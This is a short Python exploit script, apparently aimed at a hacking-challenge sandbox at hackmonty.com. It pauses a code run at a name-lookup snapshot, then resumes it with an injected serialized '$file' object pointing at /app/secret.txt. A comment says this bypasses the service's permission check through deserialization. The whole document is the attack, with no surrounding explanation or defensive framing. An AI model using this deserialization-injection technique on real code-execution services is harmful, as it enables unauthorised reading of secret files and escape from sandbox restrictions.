import httpx, json, time
client = httpx.Client(timeout=30)

# Step 1: Trigger a name_lookup_snapshot
code = "print(vars)"
r = client.post("https://hackmonty.com/run/",
    headers={"content-type": "application/json"},
    json={"code": code}, timeout=15)
body = r.json()
print(f"=== name_lookup: vars ===")
print(f"kind: {body.get('kind')}")
print(f"id: {body.get('id')}")
print(f"snapshot_id: {body.get('snapshot_id')}")
print(f"name: {body.get('name')}")

snapshot_id = body.get('snapshot_id') or body.get('id')
name = body.get('name')

if snapshot_id and name:
    # Try injecting a $file object pointing to /app/secret.txt
    # This bypasses the permission check because the file object is created internally
    # through deserialization, not through open()
    resume_value = {
        "$file": {
            "path": "/app/secret.txt",
            "mode": "r",
            "position": 0
        }
    }
    
    print(f"\n=== Resuming with file object ===")
    resume = {"kind": "name_lookup", "value": resume_value}
    r2 = client.post(f"https://hackmonty.com/run/{snapshot_id}/",
        headers={"content-type": "application/json"},
        json=resume, timeout=15)
    body2 = r2.json()
    print(f"kind: {body2.get('kind')}")
    print(f"print: {body2.get('print_output', '')}")
    print(f"output: {body2.get('output')}")
    if body2.get('error'):
        print(f"error: {body2.get('error')[:500]}")
    if body2.get('kind') == 'name_lookup_snapshot':
        print(f"next name: {body2.get('name')}")
        # Keep resolving
        sid2 = body2.get('id')
        r3 = client.post(f"https://hackmonty.com/run/{sid2}/",
            headers={"content-type": "application/json"},
            json={"kind": "name_lookup", "value": resume_value}, timeout=15)
        body3 = r3.json()
        print(f"kind2: {body3.get('kind')}")
        print(f"print2: {body3.get('print_output', '')}")

client.close()
